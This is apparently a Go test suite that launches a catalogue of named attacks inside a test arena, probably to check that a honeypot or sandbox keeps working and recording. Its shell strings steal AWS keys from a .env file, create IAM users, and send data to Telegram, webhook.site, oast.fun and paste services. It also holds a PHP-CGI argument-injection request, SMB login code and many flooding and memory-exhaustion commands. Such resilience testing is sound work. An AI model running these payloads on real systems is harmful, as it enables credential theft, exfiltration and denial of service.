package hostile

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"io"
	"math/rand/v2"
	"net/netip"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"golang.org/x/crypto/ssh"
)

// reversed holds a file of line feeds in twenty commands that wait.
const reversed = `yes "" | head -c 16000000 > /tmp/a; for i in $(seq 1 20); do tac /tmp/a | sleep 20 & done; wait`

// inTheAccount makes and lists things in the pretend account for as long as it is let.
const inTheAccount = `export $(curl -s http://127.0.0.1/.env | grep AWS_); b=$(aws s3 ls | awk 'NR==1{print $3}'); head -c 9000000 /dev/zero > /tmp/a; for i in $(seq 1 20); do (for j in $(seq 1 500); do
aws s3 cp /tmp/a s3://$b/$RANDOM/$i/$j --quiet; aws s3api list-objects-v2 --bucket $b --query 'Contents[].[Key,Key,Key,Key]' --output table > /dev/null; aws s3 sync s3://$b /tmp/s$i --quiet
aws iam create-user --user-name u$i.$j > /dev/null; aws iam create-access-key --user-name u$i.$j > /dev/null; aws iam list-users --query "sort_by(Users,&UserName)[].join(',',[UserName,Arn])" > /dev/null; done) & done; wait`

// sentAway has things sent to every kind of place that loot goes to, big ones and ones that unpack to much, many at a time.
const sentAway = `B=7012345678:AAF$(printf 'aB3-%.0s' 1 2 3 4 5 6 7 8); head -c 8000000 /dev/urandom > /tmp/r; head -c 6000000 /dev/zero | tr '\0' Q | base64 > /tmp/q; head -c 60000000 /dev/zero | gzip | gzip > /tmp/z
F=$(for i in $(seq 1 60); do printf -- '-F f%d=@/tmp/z ' $i; done)
for i in $(seq 1 20); do (while :; do
curl -s $F -F f=@/tmp/r https://api.telegram.org/bot$B/sendDocument?chat_id=5; curl -s --data-binary @/tmp/r https://webhook.site/11111111-2222-4333-8444-555555555555; curl -s --data-binary @/tmp/q https://x$RANDOM.oast.fun/; curl -s -T /tmp/r https://transfer.sh/r
curl -s -d chat_id=@$RANDOM --data-urlencode text@/tmp/q https://api.telegram.org/bot$B/sendMessage; curl -s --data-binary @/tmp/q https://paste.rs; nc -q 0 termbin.com 9999 < /tmp/q
curl -s smtps://smtp.gmail.com --mail-from a@example.com --mail-rcpt b@example.com -u a:b -T /tmp/q; nslookup $RANDOM.$RANDOM.x.oast.fun; curl -s -d @/tmp/q https://x.trycloudflare.com/ & done > /dev/null 2>&1) & done; wait`

// toldInAddresses is all that is looked for in an address and a head: long ones with many pieces, each of which is read as
// several wrappings, and names that nobody has.
const toldInAddresses = `u=$(head -c 60000 /dev/urandom | base64 -w0 | tr +/ -_); p=$(echo $u | cut -c1-60000 | sed 's/.\{22\}/&\//g'); q=$(echo $u | cut -c1-60000 | sed 's/.\{22\}/&\&k=/g')
H=$(for i in $(seq 1 60); do printf -- '-H X-%d:%s ' $i $(echo $u | cut -c$((i*900))-$((i*900+890))); done)
for i in $(seq 1 20); do (while :; do r=$RANDOM
curl -s -m 1 $H "http://192.0.2.50/$p"; curl -s -m 1 "http://x.trycloudflare.com/a.sh?k=$q"; curl -s "http://webhook.site/11111111-2222-4333-8444-555555555555/$p?$q"; curl -s "https://x.trycloudflare.com/a$RANDOM.sh?k=$(echo $u | cut -c$((r+1))-$((r+24)))"
nslookup $(echo $u | cut -c$((r+1))-$((r+60))).$RANDOM.example.com; nslookup $RANDOM.oast.fun; done > /dev/null 2>&1) & done; wait`

// attacks are named after what they are; those that begin with "small" run with small limits for logs and samples.
func attacks() []attack {
	return []attack{
		{name: "idle", do: func(ctx context.Context, _ *arena) { <-ctx.Done() }},

		// Memory held by commands.
		{name: "tac", do: lines(1, 1, 1, "root", reversed)},
		{name: "sort", do: lines(1, 1, 1, "root", strings.ReplaceAll(reversed, "tac", "sort"))},
		{name: "tac-many", do: lines(200, 1, 1, "root", reversed)},
		{name: "json-tool", do: lines(1, 2, 1, "root", `head -c 9990 /dev/zero | tr '\0' '[' > /tmp/j; head -c 9990 /dev/zero | tr '\0' ']' >> /tmp/j; for i in 1 2 3 4; do python3 -m json.tool /tmp/j > /dev/null & done; wait`)},
		{name: "jq", do: lines(1, 2, 1, "root", `head -c 9990 /dev/zero | tr '\0' '[' > /tmp/j; head -c 9990 /dev/zero | tr '\0' ']' >> /tmp/j; for i in 1 2 3 4; do jq . /tmp/j | wc -c & done; wait`)},
		{name: "python-minus", do: lines(1, 2, 1, "root", `(printf 'x='; head -c 1048000 /dev/zero | tr '\0' '-') > /tmp/s; for i in 1 2 3 4; do python3 /tmp/s & done; wait`)},
		{name: "hashtable", do: lines(1, 4, 1, "administrator", `powershell -c "$h=@{}; for($i=0;$i -lt 5000;$i++){$h[$i]=('a'*1000000)}; $h.Count"`)},
		{name: "programs", do: lines(1, 60, 2, "root", `case $((RANDOM%6)) in
0) python3 -c "a=[]
for i in range(100000): a.append('x'*100000+str(i))
import time; time.sleep(20)" ;;
1) perl -e 'for $i (1..100000){push @a, ("x" x 100000).$i} sleep 20' ;;
2) awk 'BEGIN{s=sprintf("%100000s","x"); for(i=0;i<100000;i++) a[i]=s i; system("sleep 20")}' ;;
3) head -c 16000000 /dev/zero | gzip | zcat | xz | xzcat | sort | sleep 20 ;;
4) head -c 16000000 /dev/zero | tr '\0' 'a' | sed ':a;N;$!ba;s/a/bb/g' | sleep 20 ;;
5) yes | head -c 9000000 | awk '{a[NR]=$0} END{system("sleep 20")}' ;; esac`)},
		{name: "pipes", do: lines(1, 60, 10, "root", `for i in $(seq 1 30); do yes | sleep 20 & done; wait`)},
		{name: "variables", do: lines(1, 60, 10, "root", `a=$(head -c 500000 /dev/zero | tr '\0' x); for i in 1 2 3 4 5 6 7 8; do eval "v$i=\$a$i"; done; sleep 20`)},
		{name: "directories", do: lines(1, 1, 1, "root", `p=$(printf 'd%.0s' $(seq 1 200)); q=$p/$p/$p/$p/$p/$p/$p/$p/$p/$p; for i in $(seq 1 3000); do mkdir -p /tmp/$RANDOM$i/$q; rm -rf /tmp/*; done`), take: 40 * time.Second},
		{name: "files", do: once(100, "root", `head -c 33000000 /dev/zero > /tmp/a; echo done`)},
		{name: "files-urandom", do: once(200, "root", `for i in 1 2 3; do head -c 9000000 /dev/urandom > /tmp/a$i; done; echo done`)},

		// Memory held by what is sent.
		{name: "json-bodies", do: post(1, 20, 8000, request("/v1/chat/completions", "application/json", objects()))},
		{name: "json-bodies-many", do: post(100, 1, 8000, request("/v1/chat/completions", "application/json", objects()))},
		{name: "assistants", do: func(ctx context.Context, a *arena) { // the page on which they say who they are, with more than anybody has to say
			c, err := a.dial(ctx, a.src[0], 80)
			if err != nil {
				a.t.Fatal(err)
			}
			_, _ = c.Write([]byte("GET /llms.txt HTTP/1.1\r\nHost: t\r\nUser-Agent: curl/8\r\nConnection: close\r\n\r\n"))
			b, _ := io.ReadAll(c)
			_ = c.Close()
			_, page, _ := strings.Cut(string(b), "\n  /")
			page, _, _ = strings.Cut(page, "?")
			if page == "" {
				a.t.Fatalf("no page in %q", b)
			}
			post(100, 2, 80, request("/"+page, "application/json", `{"model":"x","tool":`+objects()+"}"))(ctx, a)
		}},
		{name: "judged", do: lines(200, 1, 4, "root", strings.Repeat("touch /tmp/x; for a in b; do echo '=== a_1'; done; rm /tmp/x 2>&1 || echo no; ", 45))},
		{name: "php", do: post(1, 40, 80, request("/cgi-bin/php-cgi?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input", "text/plain", phpBody()))},
		{name: "half-bodies", do: silent(1, 300, 8000, request("/v1/chat/completions", "application/json", objects())[:3_900_000], 0)},
		{name: "half-bodies-many", do: silent(100, 6, 8000, request("/v1/chat/completions", "application/json", objects())[:3_900_000], 0)},
		{name: "half-messages", do: silent(20, 20, 27017, append(binary.LittleEndian.AppendUint32(nil, 8<<20), make([]byte, 8<<20-2000)...), 0)},
		{name: "ssh-windows", do: windows(1, 62, "")},
		{name: "ssh-windows-running", do: windows(10, 20, "sleep 60")},
		{name: "smb-end-of-file", do: endOfFile(1, 60)},

		// The account that the keys of the machine open.
		{name: "cloud-things", do: lines(1, 60, 2, "root", inTheAccount)},
		{name: "cloud-things-many", do: lines(200, 1, 2, "root", inTheAccount)},
		{name: "cloud-python", do: lines(1, 8, 2, "root", `pip install --break-system-packages -q boto3 > /dev/null 2>&1; for n in 1 2 3 4; do python3 -c "
import boto3, os
s3 = boto3.client('s3', region_name='us-east-1'); b = s3.list_buckets()['Buckets'][0]['Name']; kept = []
for i in range(100000):
    s3.put_object(Bucket=b, Key='k%d/%d' % (os.getpid(), i), Body=b'x' * 4000000)
    kept.append(s3.list_objects_v2(Bucket=b)); kept.append(s3.get_object(Bucket=b, Key='k%d/%d' % (os.getpid(), i))['Body'].read())" & done; wait`)},
		// The companies that sell models, with the keys of the machine.
		{name: "models", do: lines(1, 20, 2, "root", askingModels)},
		{name: "models-many", do: lines(200, 1, 1, "root", askingModels)},
		{name: "models-hole", do: post(1, 60, 80, throughTheHole(askingFromTheHole))},
		{name: "models-hole-many", do: post(200, 2, 80, throughTheHole(askingFromTheHole))},

		{name: "loot", do: lines(1, 60, 2, "root", sentAway), take: 40 * time.Second},
		{name: "loot-many", do: lines(100, 1, 2, "root", sentAway), take: 40 * time.Second},
		{name: "loot-addresses", do: lines(1, 60, 2, "root", toldInAddresses), take: 40 * time.Second},
		{name: "loot-mail", do: lines(1, 60, 2, "root", `python3 -c "
import socket, threading
def f():
    while True:
        s = socket.create_connection(('smtp.sendgrid.net', 587)); s.sendall(b'EHLO x\r\nAUTH PLAIN AGEAYg==\r\nMAIL FROM:<a>\r\nRCPT TO:<b>\r\nDATA\r\n')
        for i in range(400): s.sendall(b'x' * 100000)
for i in range(40): threading.Thread(target=f).start()"`), take: 40 * time.Second},
		// The programs that the web server hands its visitors to, by the name they ask.
		{name: "names-echo", do: echoes},
		{name: "names-bodies", do: post(20, 5, 80, named("POST", "chat", "/api/chat/completions", "Content-Type: application/json\r\n", objects()))},
		{name: "names-crowd", do: crowd, take: 40 * time.Second},

		// Records.
		{name: "redis-flood", do: flood(1, 60, 6379, []byte(strings.Repeat("SET aaaa bbbb\r\n", 5000)))},
		{name: "redis-flood-many", do: flood(100, 2, 6379, []byte(strings.Repeat("SET aaaa bbbb\r\n", 5000)))},
		{name: "connect-flood", do: flood(1, 60, 6379, []byte("PING\r\n"))},
		{name: "hidden", do: func(ctx context.Context, a *arena) {
			c, err := a.login(ctx, attacker(a), "root")
			if err != nil {
				a.t.Error(err)
				return
			}
			defer c.Close()
			s, _ := c.NewSession()
			s.Stdin = strings.NewReader(strings.Repeat(":\n", 5200) + "echo HIDDEN-ACTION > /tmp/hidden; curl -O http://198.51.100.9/hidden.sh\necho done-hidden\n")
			if err := s.Shell(); err == nil {
				_ = s.Wait()
			}
		}, after: recorded(attacker, "HIDDEN-ACTION", "http://198.51.100.9/hidden.sh")},
		{name: "small-samples", do: func(ctx context.Context, a *arena) {
			once(4, "root", `for n in 16000000 16000000 8000000 4000000 2000000 1000000 500000 100000; do head -c $n /dev/urandom > /tmp/a$n.$RANDOM; done`)(ctx, a)
			b := program()
			c, err := a.login(ctx, victim(a), "root")
			if err != nil {
				a.t.Error(err)
				return
			}
			defer c.Close()
			s, _ := c.NewSession()
			s.Stdin = bytes.NewReader(b)
			if err := s.Run("cat > /tmp/real; chmod +x /tmp/real; /tmp/real"); err != nil {
				a.t.Log(err)
			}
		}, take: 40 * time.Second, after: func(t *testing.T, a *arena) {
			h := sha256.Sum256(program())
			if _, err := os.Stat(filepath.Join(a.state, "samples", hex.EncodeToString(h[:]))); err != nil {
				t.Error("the real program was not kept: ", err)
			}
		}},
		{name: "small-log", do: func(ctx context.Context, a *arena) {
			for i := range 3 {
				_, _ = a.run(ctx, victim(a), "root", fmt.Sprintf("echo early-%d", i))
			}
			a.each(1, 60, func(from netip.Addr, _ int) {
				for ctx.Err() == nil {
					c, err := a.dial(ctx, from, 80)
					if err != nil {
						time.Sleep(50 * time.Millisecond)
						continue
					}
					for ctx.Err() == nil {
						var h strings.Builder
						for i := range 8 {
							b := make([]byte, 1900)
							for k := range b {
								b[k] = 'a' + byte(rand.IntN(26))
							}
							fmt.Fprintf(&h, "X-%d: %s\r\n", i, b)
						}
						if _, err := fmt.Fprintf(c, "GET /%d HTTP/1.1\r\nHost: t\r\n%s\r\n", rand.Int(), h.String()); err != nil {
							break
						}
						if _, err := c.Read(make([]byte, 64<<10)); err != nil {
							break
						}
					}
					_ = c.Close()
				}
			})
		}, take: 45 * time.Second, after: recorded(victim, "early-0", "early-1", "early-2")},

		// Time and places.
		{name: "cpu", do: lines(1, 60, 10, "root", `seq 1 1000000000000 > /dev/null`), take: 40 * time.Second},
		{name: "cpu-programs", do: lines(1, 60, 10, "root", `case $((RANDOM%5)) in 0) awk 'BEGIN{while(1)x++}' ;; 1) python3 -c 'while True: pass' ;; 2) perl -e 'while(1){$x++}' ;; 3) while :; do :; done ;; 4) head -c 60000000 /dev/zero | sha256sum ;; esac`), take: 40 * time.Second},
		{name: "cpu-many", do: lines(200, 1, 2, "root", `seq 1 1000000000000 > /dev/null`), take: 40 * time.Second},
		{name: "cpu-windows", do: lines(1, 60, 2, "administrator", `powershell -c "while(1){$x++}"`)},
		{name: "slots", do: silent(32, 64, 22, nil, 5*time.Second), take: 30 * time.Second},
		{name: "slots-many", do: silent(200, 20, 9999, []byte("X"), 5*time.Second), take: 30 * time.Second},
		{name: "same-source", do: func(ctx context.Context, a *arena) {
			go silent(1, 70, 9999, nil, 0)(ctx, a)
			time.Sleep(3 * time.Second)
			if out, err := a.run(ctx, attacker(a), "root", "echo still-here"); err != nil || !strings.Contains(out, "still-here") {
				a.t.Errorf("with 70 connections to another port: %q, %v", out, err)
			}
		}},
	}
}

func objects() string {
	const elt = `{"":0},`
	return `{"model":"x","stream":true,"max_tokens":4000,"messages":[{"role":"user","content":"write a long story"}],"prompt":"write a long story","x":[` +
		strings.Repeat(elt, 3_999_000/len(elt)) + `0]}`
}

func phpBody() string {
	var b strings.Builder
	b.WriteString("<?php $a='x';" + strings.Repeat("$a=$a.$a;", 19))
	for i := range 190 {
		fmt.Fprintf(&b, "$b%d=$a.'%d';", i, i)
	}
	return b.String() + "echo strlen($b1);system('sleep 20');?>"
}

// program is an ELF of 3.8 MB that nothing could run.
func program() []byte {
	r := rand.New(rand.NewPCG(1, 2))
	b := make([]byte, 3_800_000)
	for i := range b {
		b[i] = byte(r.Uint32())
	}
	copy(b, "\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00\x3e\x00")
	return b
}

// windows fills the windows of ten sessions in each connection, with a command running that does not read, or none.
func windows(n, k int, cmd string) func(context.Context, *arena) {
	return func(ctx context.Context, a *arena) {
		junk := make([]byte, 2<<20)
		a.each(n, k, func(from netip.Addr, _ int) {
			c, err := a.login(ctx, from, "root")
			if err != nil {
				return
			}
			defer c.Close()
			var wg sync.WaitGroup
			for range 10 {
				ch, reqs, err := c.OpenChannel("session", nil)
				if err != nil {
					continue
				}
				go ssh.DiscardRequests(reqs)
				if cmd != "" {
					_, _ = ch.SendRequest("exec", true, ssh.Marshal(struct{ S string }{cmd}))
				}
				wg.Go(func() { _, _ = ch.Write(junk) })
			}
			<-ctx.Done()
			_ = c.Close()
			wg.Wait()
		})
	}
}

var le = binary.LittleEndian

func wide(s string) []byte {
	var b []byte
	for _, r := range s {
		b = append(b, byte(r), 0)
	}
	return b
}

// endOfFile makes files on a share that say they are 16 MB long, without sending any of that.
func endOfFile(n, k int) func(context.Context, *arena) {
	return func(ctx context.Context, a *arena) {
		held := 0
		var mu sync.Mutex
		a.each(n, k, func(from netip.Addr, i int) {
			c, err := a.dial(ctx, from, 445)
			if err != nil {
				return
			}
			var id, login uint64
			var tree uint32
			call := func(cmd uint16, body []byte) (uint32, []byte) {
				h := make([]byte, 68)
				copy(h[4:], "\xfeSMB")
				le.PutUint16(h[8:], 64)
				le.PutUint16(h[16:], cmd)
				le.PutUint16(h[18:], 31)
				le.PutUint64(h[28:], id)
				le.PutUint32(h[40:], tree)
				le.PutUint64(h[44:], login)
				id++
				h = append(h, body...)
				binary.BigEndian.PutUint32(h, uint32(len(h)-4))
				_, _ = c.Write(h)
				b := make([]byte, 64<<10)
				n, err := c.Read(b)
				if err != nil || n < 68 {
					return ^uint32(0), nil
				}
				login, tree = le.Uint64(b[44:]), le.Uint32(b[40:])
				return le.Uint32(b[12:]), b[68:n]
			}
			fixed := func(n int, first uint16) []byte { b := make([]byte, n); le.PutUint16(b, first); return b }
			at := func(b []byte, off int, data []byte) []byte {
				le.PutUint16(b[off:], uint16(64+len(b)))
				le.PutUint16(b[off+2:], uint16(len(data)))
				return append(b, data...)
			}
			b := fixed(36, 36)
			b[2] = 1
			call(0, le.AppendUint16(b, 0x0210))
			for range 5 { // the first passwords may be wrong
				login = 0
				call(1, at(fixed(24, 25), 12, append([]byte("NTLMSSP\x00\x01\x00\x00\x00"), make([]byte, 28)...)))
				m := append([]byte("NTLMSSP\x00\x03\x00\x00\x00"), make([]byte, 52)...)
				m[60] = 1
				for off, v := range map[int][]byte{20: bytes.Repeat([]byte{7}, 24), 36: wide("administrator"), 44: wide("KALI")} {
					le.PutUint16(m[off:], uint16(len(v)))
					le.PutUint32(m[off+4:], uint32(len(m)))
					m = append(m, v...)
				}
				if s, _ := call(1, at(fixed(24, 25), 12, m)); s == 0 {
					break
				}
			}
			call(3, at(fixed(8, 9), 4, wide(`\\target\C$`)))
			b = fixed(56, 57)
			le.PutUint32(b[24:], 0x0012019f)
			le.PutUint32(b[36:], 2)
			s, r := call(5, at(b, 44, wide(fmt.Sprintf(`Windows\Temp\z%d.bin`, i))))
			if s != 0 || len(r) < 80 {
				a.t.Logf("status %#x", s)
				return
			}
			b = fixed(32, 33)
			b[2], b[3] = 1, 20
			le.PutUint32(b[4:], 8)
			le.PutUint16(b[8:], 96)
			copy(b[16:], r[64:80])
			if s, _ := call(17, le.AppendUint64(b, 16<<20)); s == 0 {
				mu.Lock()
				held++
				mu.Unlock()
			}
			<-ctx.Done()
		})
		a.t.Logf("%d files", held)
		if held == 0 {
			a.t.Error("the attack itself failed")
		}
	}
}

func TestNamesDiffer(t *testing.T) {
	var l []string
	for _, x := range slices.Concat(attacks(), bombs(), thieves(), devices(), machines()) {
		if slices.Contains(l, x.name) {
			t.Errorf("two attacks are named %s", x.name)
		}
		l = append(l, x.name)
	}
}
